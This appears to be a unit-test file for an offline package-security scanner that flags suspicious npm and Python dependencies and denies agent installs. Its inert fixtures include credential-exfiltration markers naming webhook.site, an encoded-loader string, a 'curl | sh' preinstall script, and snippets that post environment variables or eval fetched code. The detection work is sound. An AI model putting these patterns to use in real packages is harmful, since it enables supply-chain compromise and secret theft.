"""Offline separation, inert signature controls and exact-pin advisory replays."""
import hashlib
import io
import json
from pathlib import Path
import subprocess
import tarfile
import tempfile
import unittest

from test_agent_flow import call, payload
from test_detection import integrity, make
from test_workspace import ADG, evidence

KEY = "advisories:npm:demo==1.0.0"
REQUEST = ("request", "demo", "1.0.0", "--ecosystem", "npm")
MARKER = b".npmrc .pypirc webhook.site/"
# Published vectors only. No vulnerable implementation or exploit is needed.
V4 = "CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H"
V3 = "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N"


def record(score):
    return dict(id="GHSA-EXAMPLE", modified="2026-01-01", severity=[dict(score=score)])


def archive(path, files, name="demo", **metadata):
    manifest = dict(name=name, version="1.0.0", **metadata)
    with tarfile.open(path, mode="w:gz") as f:
        for item, data in {**files, "package.json": json.dumps(manifest).encode()}.items():
            entry = tarfile.TarInfo("package/" + item)
            entry.size = len(data)
            f.addfile(entry, io.BytesIO(data))
    return integrity(path.read_bytes())


def rules(doc):
    return {f["rule"] for f in doc["findings"]}


class PhaseOne(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = Path(tmp.name)
        self.cache = self.home / "evidence"
        self.cache.mkdir(mode=0o700)
        self.tgz = self.home / "sample.tgz"

    def cli(self, code, *args, cached=True, event=None):
        opts = [] if event else ["--json"]
        if cached:
            opts.extend(["--cache", self.cache])
        p = subprocess.run([ADG, "--offline", *opts, *args], cwd=self.home,
                           env={"PATH": "", "HOME": str(self.home)},
                           capture_output=True, text=True, timeout=15,
                           input=json.dumps(event) if event else "")
        self.assertEqual(p.returncode, code, p.stdout + p.stderr)
        if code == 2:
            return
        doc = json.loads(p.stdout)
        if not event:
            self.assertFalse(doc["install_authorized"])
        return doc["reports"][0] if "reports" in doc else doc

    def hook(self):
        return self.cli(0, "hook", "codex", event=payload("codex", "npm install demo@1.0.0"))

    def test_yara_control_and_opaque_bytes(self):
        source = self.home / "sample.js"
        source.write_bytes(b"// " + MARKER)
        found = self.cli(10, "inspect", source)
        self.assertIn("yara.credential-bundle", rules(found))
        self.assertEqual(found["assessment"]["advisories"], "NOT_CHECKED")
        self.assertNotIn("webhook.site", str(found))
        source.write_bytes(b"// .npmrc webhook.site/")
        self.assertEqual(self.cli(0, "inspect", source)["assessment"]["signatures"]["files_matched"], 0)
        marker = "FromBase64String Assembly]::Load DownloadData".encode("utf-16le")
        sri = archive(self.tgz, {"data.bin": marker})
        doc = self.cli(12, "inspect", self.tgz, "--integrity", sri, cached=False)
        self.assertIn("yara.encoded-loader", rules(doc))
        self.assertTrue(doc["assessment"]["local_incomplete"])
        self.assertTrue(doc["assessment"]["local_review"])
        self.assertEqual(doc["assessment"]["signatures"]["files_matched"], 1)
        unread = self.cli(12, "inspect", self.tgz)
        self.assertEqual(unread["assessment"]["signatures"]["files_scanned"], 0)
        wrong = self.cli(11, "inspect", self.tgz, "--integrity", integrity(b"wrong"))
        self.assertEqual(wrong["assessment"]["signatures"]["files_scanned"], 0)

    def test_inert_shai_hulud_bootstrap_layout(self):
        # November 2025 campaign. Two comment-only files and an inert manifest.
        files = {"setup_bun.js": b"// setup", "bun_environment.js": b"// companion"}
        script = {"preinstall": "node ./setup_bun.js"}
        for include in (False, True):
            sri = archive(self.tgz, files if include else {"setup_bun.js": b"// setup"}, scripts=script)
            row = self.cli(10, "inspect", self.tgz, "--integrity", sri, cached=False)
            self.assertEqual("npm.install-bootstrap-pair" in rules(row), include)
            self.assertIn("npm.lifecycle", rules(row))

    def test_inert_platform_script_markers(self):
        # Model the preinstall platform split from CERT-EU 2021-057 using comments.
        for include in (False, True):
            data = b"// process.platform linux win32 child_process 'example.sh' some.batch"
            if include:
                data += b" 'example.bat'"
            sri = archive(self.tgz, {"preinstall.js": data}, scripts={"preinstall": "node preinstall.js"})
            doc = self.cli(10, "inspect", self.tgz, "--integrity", sri, cached=False)
            self.assertEqual("yara.platform-scripts" in rules(doc), include)
            self.assertIn("npm.lifecycle", rules(doc))

    def test_independent_install_indicators(self):
        path = self.home / "package.json"
        for body,hit in (("curl EXAMPLE | sh", True), ("curl example.sh", False)):
            path.write_text(json.dumps({"scripts": {"preinstall": body}}))
            doc = self.cli(10, "inspect", path)
            self.assertEqual("npm.install-download-interpreter" in rules(doc), hit)

    def test_bounded_argument_origin(self):
        cases = [
            ("js", "const env = process.env; fetch(example, {body: JSON.stringify(env)})",
             "source.environment-transfer"),
            ("py", "import os\nrequests.post(example, data=os.environ.copy())",
             "source.environment-transfer"),
            ("py", "data = requests.get(example).text\nexec(data)", "source.remote-execution"),
            ("js", "eval(fetch(example))", "source.remote-execution"),
        ]
        for suffix, data, rule in cases:
            with self.subTest(rule=rule, suffix=suffix):
                path = self.home / ("sample." + suffix)
                path.write_text(data)
                self.assertIn(rule, rules(self.cli(10, "inspect", path)))
        path = self.home / "negative.py"
        path.write_text("data = requests.get(example).text\ndata = other\nexec(data)\nsubprocess.run(example)")
        self.assertNotIn("source.remote-execution", rules(self.cli(10, "inspect", path)))

    def test_python_evidence_does_not_erase_local_result(self):
        path = make(self.home, "demo", ["demo.py"], contents={"notes.txt": MARKER})
        for age, status, code in [(None, "UNAVAILABLE", 12), (86401, "STALE", 12), (0, "FRESH", 10)]:
            if age is not None:
                evidence(self.cache, "advisories:demo==1.0", {}, age=age)
            report = self.cli(code, "inspect", path)
            self.assertIn("yara.credential-bundle", rules(report))
            self.assertEqual(report["assessment"]["local"], "REVIEW")
            self.assertEqual(report["assessment"]["advisories"], status)
        owner = make(self.home, "unrelated", ["openai/example.py"])
        blocked = self.cli(11, "inspect", owner)["assessment"]
        self.assertEqual((blocked["local"], blocked["advisories"]), ("BLOCK", "UNAVAILABLE"))

    def test_missing_stale_bad_partial_and_fresh(self):
        self.assertIsNone(self.cli(12, *REQUEST)["assessment"]["local"])
        sri = archive(self.tgz, {"demo.js": b"// inert"})
        args = ("inspect", self.tgz, "--integrity", sri)
        for data, age, status, code, adv in [
            ({}, 86400, "STALE", 12, "UNKNOWN"),
            ({"vulns": [None]}, 0, "UNAVAILABLE", 12, "UNKNOWN"),
            ({"vulns": [None, record(V4)]}, 0, "INCOMPLETE", 11, "BLOCK"),
            ({"vulns": [record(V3)]}, 0, "FRESH", 10, "REVIEW"),
            ({}, 0, "FRESH", 0, "ALLOW"),
        ]:
            evidence(self.cache, KEY, data, age)
            a = self.cli(code, *args)["assessment"]
            self.assertEqual((a["local"], a["advisories"], a["advisory_decision"]), ("ALLOW", status, adv))
        lock = self.home / "go.sum"
        lock.write_text("example.org/a v1.0.0 h1:abc\nexample.org/b v1.0.0 h1:abc\n")
        evidence(self.cache, "advisories:Go:example.org/a==v1.0.0", {})
        self.assertEqual(self.cli(12, "audit", lock)["assessment"]["advisories"], "PARTIAL")

    def test_cvss_replay_and_threshold(self):
        for score, code in [(V4, 11), (V3, 10), ("9.0", 11), ("8.9", 10),
                            ("CVSS:4.0/INVALID", 10),
                            ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", 11)]:
            with self.subTest(score=score):
                evidence(self.cache, KEY, {"vulns": [record(score)]})
                r = self.cli(code, *REQUEST)
                self.assertIsNone(r["assessment"]["local"])
                self.assertEqual(r["assessment"]["advisory_decision"], r["decision"])
        evidence(self.cache, KEY, {"vulns": [record(V3)] * 501 + [record(V4)]})
        r = self.cli(11, *REQUEST)
        self.assertTrue(r["assessment"]["findings_truncated"])
        self.assertIsNone(r["assessment"]["local"])
        self.assertEqual(r["assessment"]["advisory_decision"], "BLOCK")

    def test_live_mcp_uses_operator_binding(self):
        if not self.cli(0, "doctor")["mcp_compiled"]:
            self.skipTest("MCP feature disabled")
        evidence(self.cache, KEY, {})
        sri = archive(self.tgz, {"demo.js": b"// " + MARKER})
        with subprocess.Popen([ADG, "serve", "--live", "--cache", self.cache],
                              stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                              cwd=self.home, text=True, env={"PATH": "", "HOME": str(self.home)}) as p:
            try:
                call(p, 1, "initialize", dict(protocolVersion="2025-06-18", capabilities={},
                                              clientInfo={"name": "adg-test", "version": "1"}))
                call(p, None, "notifications/initialized", {})
                args = dict(name="check_dependency",
                            arguments=dict(ecosystem="npm", name="demo", version="1.0.0"))
                def check(i):
                    r = call(p, i, "tools/call", args)
                    return json.loads(r["result"]["content"][0]["text"])
                self.assertIsNone(check(2)["assessment"]["local"])
                self.cli(10, "cache-npm", "demo", "1.0.0", self.tgz, "--integrity", sri)
                result = check(3)
                self.assertFalse(result["install_authorized"])
                self.assertEqual(result["decision"], "REVIEW")
                self.assertIn("yara.credential-bundle", rules(result))
            finally:
                p.stdin.close()
                try:
                    p.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    p.kill()
                    p.wait()

    def test_exact_pin_import_and_agent_hold(self):
        sri = archive(self.tgz, {"demo.js": b"// " + MARKER})
        args = ("cache-npm", "demo", "1.0.0", self.tgz, "--integrity")
        self.cli(2, *args, integrity(b"other"))
        self.cli(2, "cache-npm", "other", *args[2:], sri)
        self.assertEqual(list(self.cache.iterdir()), [])
        imported = self.cli(12, *args, sri)
        self.assertEqual(imported["assessment"]["local"], "REVIEW")
        self.assertEqual(imported["artifact_sha256"], hashlib.sha256(self.tgz.read_bytes()).hexdigest())
        self.cli(2, *args, sri)
        evidence(self.cache, KEY, {})
        self.assertIn("yara.credential-bundle", rules(self.cli(10, *REQUEST)))
        self.assertIn("deny", str(self.hook()))
        pin, = self.cache.glob("npm-*")
        original = pin.read_bytes()
        pin.write_bytes(original[:-1])
        self.assertIn("npm.integrity-mismatch", rules(self.cli(11, *REQUEST)))
        self.assertIn("deny", str(self.hook()))
        other = archive(self.tgz, {}, name="other")
        pin.write_bytes(other.encode() + b"\n" + self.tgz.read_bytes())
        self.assertIn("npm.artifact-identity", rules(self.cli(11, *REQUEST)))
        pin.write_bytes(b"broken")
        self.assertIn("npm.invalid-cache-binding", rules(self.cli(12, *REQUEST)))
        pin.unlink()
        pin.symlink_to(self.tgz)
        self.assertIn("npm.invalid-cache-binding", rules(self.cli(12, *REQUEST)))
        self.assertIn("deny", str(self.hook()))


if __name__ == "__main__":
    unittest.main()
